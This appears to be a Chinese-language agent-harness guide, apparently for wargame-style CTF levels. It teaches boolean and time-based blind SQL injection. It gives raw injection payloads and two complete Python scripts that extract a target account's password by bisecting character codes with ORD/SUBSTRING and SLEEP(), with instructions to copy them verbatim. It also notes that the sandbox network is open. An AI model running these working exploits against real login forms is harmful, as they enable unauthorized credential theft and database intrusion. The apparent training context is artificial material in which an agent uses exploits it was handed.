---
source: "harness 自建（通用盲注技巧，训练指引阶段一主题）"
version: "1.0"
category: web
---

# 盲注：按位二分，别逐字符扫

## 什么时候用

注入点按真/假返回不同结果（不直接回显数据），只能靠**布尔判断**把字符一个个逼出来。

> **先看源码再选脚本**：如果「存在/不存在」那两行 `echo` 都被注释掉了，
> 响应正文永远不变 → 用本文末尾的**时间型盲注**脚本（判据是耗时），
> 不要用布尔脚本（判据 `TRUE_WORD in html` 会永远为假）。
>
> 两份脚本的 payload 都**不要**再套一层 `password LIKE '...'`：
> 条件位置直接写 `ORD(SUBSTRING(password,pos,1)) > mid` 这样的布尔表达式就够了。

## 核心：用大小比较做二分

对每一位 `pos`，不要把 62 个候选字符逐个试（一位 62 次请求，N 位就是 62×N 次），
而是比较字符的**码值**：

```sql
ORD(SUBSTRING(password,1,1)) > 77      -- 条件片段，嵌进下面那套完整 payload 里
ORD(SUBSTRING(password,1,1)) = 77      -- 等值校验用
```

ASCII 可打印字符在 32..126 之间，每次请求把候选区间减半 → **每位只要 ~6 次请求**。
（完整 payload 怎么拼见下一节：必须闭合源码的引号并限定到目标那一行。）

数据库函数名不同：MySQL `ORD(SUBSTRING(...))`、PostgreSQL `ASCII(SUBSTRING(...))`、
SQLite `UNICODE(SUBSTRING(...))`。

## 二分版的比较式怎么写

条件必须**限定到目标那一行**，否则表里任何一行成立都算真，取出来的字符是乱的：

- MySQL：`" OR (username='<下一关账号>' AND ORD(SUBSTRING(password,{pos},1)) > {mid}) -- -`
- PostgreSQL：`" OR (username='<下一关账号>' AND ASCII(SUBSTRING(password,{pos},1)) > {mid}) -- -`
- SQLite：`" OR (username='<下一关账号>' AND UNICODE(SUBSTRING(password,{pos},1)) > {mid}) -- -`

开头的引号要**和源码里 `where ...=` 后面的引号一致**（源码是双引号就用双引号）。
判定「真」用目标自己的措辞（"This user exists"）。

## 常见坑

- 判定依据要选**稳定**的字符串（"This user exists" / "Wrong secret"），
  别用会变的数字或时间戳；
- 注释符按数据库变：`-- `（带空格）、`#`（MySQL/SQLite）、`/**/`；
- `LIKE` 的 `%`/`_` 要转义（用 `BINARY` 或逐字符比较避免）；
- 布尔盲注：N 位 × ~6 次二分 ≈ 6N 次请求（N=32 时约 200 次），并行 8 路几十秒；
- **时间盲注**：必须单线程 + 每位等值校验，N 位约 N×(7+1~3)×2.1 秒（本环境 N=32 时实测 8~12 分钟），
  `sandbox.exec` 的 `timeout_seconds` 要给 900，或用 `background=true` + `sandbox.job_*`。

## 可直接跑的取口令脚本（盲注 oracle）

**沙箱里的 python3 脚本可以直接发 HTTP 请求**（沙箱不是安全边界，网络是通的），
所以别用工具一个一个手动请求（一位 ~6 次，N 位就是 6N 次，工具调用不够用）——
让脚本去跑：布尔型几十秒出结果，时间型要几分钟（见下文）。

👇 **下面这段是完整可跑的，请原样复制**（不要重写、不要改结构、不要用注释省略），
只改这 4 个值：`URL`、`USER`/`PASS`（这一关的登录凭据）、
`TARGET`（**下一关的账号**，任务目标里写着）、`TRUE_WORD`（条件成立时页面回的那句话）。
payload 那几行**一个字符都不要动**。

```python
# 检索词：盲注 按位二分 布尔盲注 ORD SUBSTRING 取口令脚本 This user exists
# ⚠️ payload 里要出现双引号时，先 `Q = '"'` 存成变量再用 f-string 拼，
#    直接写 `f"{...}\" OR ..."` 会和 f-string 的双引号撞上 → SyntaxError。
# ⚠️ 只在源码里「存在/不存在」两行 echo **没有被注释掉**时用这份（判据在响应正文）。
#    若那两行被 // 注释掉 → 响应正文永远不变，这份脚本只会打印空口令，
#    改用本文末尾的「时间型盲注」脚本（判据是响应耗时）。
import base64, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor

URL = "<这一关的入口 URL>"          # 例如 http://<host>/index.php
USER, PASS = "<这一关的用户名>", "<这一关的登录口令>"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASS}".encode()).decode()   # 别漏 'Basic '
TARGET = "<要取的那一行的账号>"      # 任务目标里写着；表里有多行时必须限定到它
TRUE_WORD = "<条件成立时页面回的那句话>"   # 照抄源码里的措辞
SECRET_LEN = 32                       # 口令长度：从源码或上一次探测里读，别默认 32

def ok(cond):
    # 引号风格照源码；条件要限定到目标那一行，否则多行里任一行成立都算真
    p = f'" OR (username=\'{TARGET}\' AND {cond}) -- -'
    r = urllib.request.Request(URL, urllib.parse.urlencode({"username": p}).encode(),
                               headers={"Authorization": AUTH})
    return TRUE_WORD in urllib.request.urlopen(r, timeout=15).read().decode()

def char(pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if ok(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"): lo = mid + 1
        else: hi = mid
    return chr(lo)

# 布尔预言没有时间成分，所以位置之间可以并行（时间型盲注不行，见下文）
with ThreadPoolExecutor(max_workers=8) as ex:
    print("PASSWORD:", "".join(ex.map(char, range(1, SECRET_LEN + 1))))
```

四个最容易抄错的地方：

1. `AUTH` 那行**必须带 `'Basic ' 前缀**（只放 base64 会 401）；
2. payload 开头的引号要**和源码一致**（源码是 `where username="..."` 就用双引号）；
3. 条件要**限定到目标那一行** `username='<下一关账号>'`，否则取出来的字符是乱的；
4. `sandbox.exec` 的 `timeout_seconds` 上限是 **900**（布尔几十秒够，时间型要跑满）。

## 预言藏在**响应时间**里的时候（时间型盲注）

### 先判断是哪一种（这一步选错，脚本一定跑不出来）

读源码，看「条件成立 / 不成立」那两行：

| 源码里 | 预言在哪 | 用哪一份脚本 |
|--------|----------|--------------|
| 两行 `echo` 都在（"This user exists" / "doesn't exist"） | **响应正文** | 上面那份布尔脚本，判据是 `TRUE_WORD in html` |
| 两行 `echo` 都被 `//` 注释掉了 | **响应耗时** | 下面这份时间脚本，判据是 `耗时 > 阈值` |

**判据一定要和源码一致**：正文被注释掉时，响应长度/哈希**永远不变**，
拿 `TRUE_WORD in html` 去判会永远返回 False，脚本跑完只会打印空口令。

### 关键：延迟要自己注入

页面本身**不会**因为条件成立而变慢（源码里没有 `sleep`）。
延迟必须由 payload 里的 `SLEEP()` 产生——**条件里没有 SLEEP，时间就永远不变**，
这是这份脚本最容易抄漏的一处。

两种可用写法（实测都有效）：

```sql
-- A：把 SLEEP 放进子查询（推荐，真条件约 baseline+2s）
" OR (SELECT SLEEP(2) FROM users WHERE username='<目标账号>' AND ORD(SUBSTRING(password,1,1))>77) -- -

-- B：IF 包一层（真条件会更慢，因为每行都算一次）
" OR IF((SELECT ORD(SUBSTRING(password,1,1)) FROM users WHERE username='<目标账号>')>77, SLEEP(2), 0) -- -
```

### 可直接跑的时间盲注脚本

👇 **下面这段是完整可跑的，请原样复制**（不要重写、不要改结构、不要用注释省略），
只改这 5 个值：`URL`、`USER`/`PASS`（这一关的登录凭据）、`TARGET_USER`（**下一关的账号**）、
`SLEEP`（秒）、`THRESHOLD`（秒，取在**基线**与**基线+SLEEP** 之间，例如基线 1.1s、
SLEEP 2s → 阈值 2.0s；不要写成「> 基线+SLEEP/2」，那会比实测可用的值还严）。
payload 那几行（尤其 `SLEEP` 和 `SELECT ... FROM users WHERE username=...`）**一个字符都不要动**。

> ⚠️ **必须单线程**（不要用 ThreadPoolExecutor）。实测：1 路取出的 8 位干净，
> 2 路开始有位错，4 路尾部位错，8 路整串变成乱码——并发的 SLEEP 会把彼此的响应时间拖长。
>
> ⚠️ **每位二分完必须用等值探测确认**。实测：网络抖动会让约 1~2% 的探测翻转，
> N 位里错一位整串就废了（实测「只二分」取出的 32 位串被下一关 401 拒绝；
> 加上等值校验后取出的串能正常登录）。所以 `char_at` 里的 `= {lo}` 那一行不能删。
>
> 单线程 N 位 × (7 次二分 + 1~3 次校验)：N=32 时本环境实测 8~12 分钟，`timeout_seconds` 给 **900**（或 `background=true` + `sandbox.job_*`）。

```python
# 检索词：时间盲注 时间型盲注 SLEEP 耗时 响应时间 sleep 脚本
# ⚠️ 只在源码里「存在/不存在」两行 echo **被 // 注释掉**时用这份（判据在响应耗时）。
#    若那两行还在 → 响应正文会变，用上面那份布尔脚本更省事。
# ⚠️ 单线程！并发会让时间预言失真（实测 8 路直接取出一串乱码）。
# ⚠️ 每一行都故意写得很短、没有嵌套 f-string——照抄时不容易把引号写错。
import base64, time, urllib.parse, urllib.request

URL = "<这一关的入口 URL>"
USER, PASS = "<这一关的用户名>", "<这一关的登录口令>"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASS}".encode()).decode()
TARGET = "<要取的那一行的账号>"
SECRET_LEN = 32                  # 口令长度：从源码或探测里读
SLEEP, THRESHOLD, BAND = 2, 2.0, 0.5   # 阈值要落在「基线」与「基线+SLEEP」之间
Q = '"'                          # 源码里字段是双引号包住的；单引号就写 Q = "'" 

def timed(cond):
    # 注意 SLEEP 在这里：条件为真 → 数据库睡 SLEEP 秒 → 响应变慢
    sql = f"{Q} OR (SELECT SLEEP({SLEEP}) FROM users WHERE username='{TARGET}' AND {cond}) -- -"
    req = urllib.request.Request(URL, data=urllib.parse.urlencode({"username": sql}).encode())
    req.add_header("Authorization", AUTH)
    t = time.time()
    try:
        urllib.request.urlopen(req, timeout=60).read()
    except Exception:
        return None
    return time.time() - t

def probe(cond, votes=3):
    hits = 0
    seen = 0
    for _ in range(votes):
        d = timed(cond)
        if d is None:
            continue
        seen += 1
        if d > THRESHOLD:
            hits += 1
        if abs(d - THRESHOLD) > BAND:
            break          # 离阈值够远，这个结果可信，不用再测
    return seen > 0 and hits * 2 > seen

def char_at(pos):
    best = 0x20
    for _ in range(3):                 # 校验不过就整位重做
        low, high = 0x20, 0x7e
        while low < high:
            mid = (low + high) // 2
            if probe(f"ORD(SUBSTRING(password,{pos},1)) > {mid}"):
                low = mid + 1
            else:
                high = mid
        best = low
        # 关键：等值校验。二分里只要有一次探测被抖动翻转，结果就偏几码。
        if probe(f"ORD(SUBSTRING(password,{pos},1)) = {low}"):
            return chr(low)
    return chr(best)

if __name__ == "__main__":
    print("baseline:", round(timed("1=0"), 2), flush=True)
    # 顺序跑，不要并行：位置之间虽然互不依赖，但并发的 SLEEP 会互相污染耗时
    password = "".join(char_at(pos) for pos in range(1, SECRET_LEN + 1))
    print("PASSWORD:", password)
```

### 要点

- **条件里必须有 `SLEEP(...)`**——只写 `ORD(SUBSTRING(...)) > mid` 而不注入延迟，
  真假两种情况的耗时完全一样，二分永远收敛到错误字符；
- **先量基线**：一次不带 SLEEP 的请求（本环境实测约 1.1s，别的目标要自己量），阈值取 baseline 与
  baseline+SLEEP 之间（2s 的 SLEEP → 阈值 2.0s）；
- **单线程跑**：并发会让时间预言失真（本环境实测：1 路干净、2 路开始错位、8 路整串乱码；
  别的目标未必同样敏感，但并发是已知风险，先按单线程跑）。
  **不要**靠减小 `SLEEP` 提速：SLEEP 越小，真假之间的余量越接近网络抖动，
  阈值就判不稳了（本环境抖动带约 0.5s）；
- **每位都要等值校验**（`ORD(SUBSTRING(password,pos,1)) = <码值>`）：只做二分的话，
  约 1~2% 的探测会被网络抖动翻转（本环境实测），N 位里错一位整串就废了
  （实测「只二分」被下一关 401 拒绝，「二分+等值校验」能正常登录）；
- 取出来的串里出现 `[ ] { } \\ ^` 这类非字母数字字符，就是二分收敛错了——
  先把并发降到 1、确认阈值，再重跑；
- 如果交上去被拒（401），别急着改关卡：**先给脚本加等值校验再重跑一次**，
  多半只是某一位被抖动带偏了；
- `sandbox.exec` 的 `timeout_seconds` 给 **900**（单线程 N=32 时本环境约 8~12 分钟；更长就用 `background=true` + `sandbox.job_status`/`job_output` 轮询）。
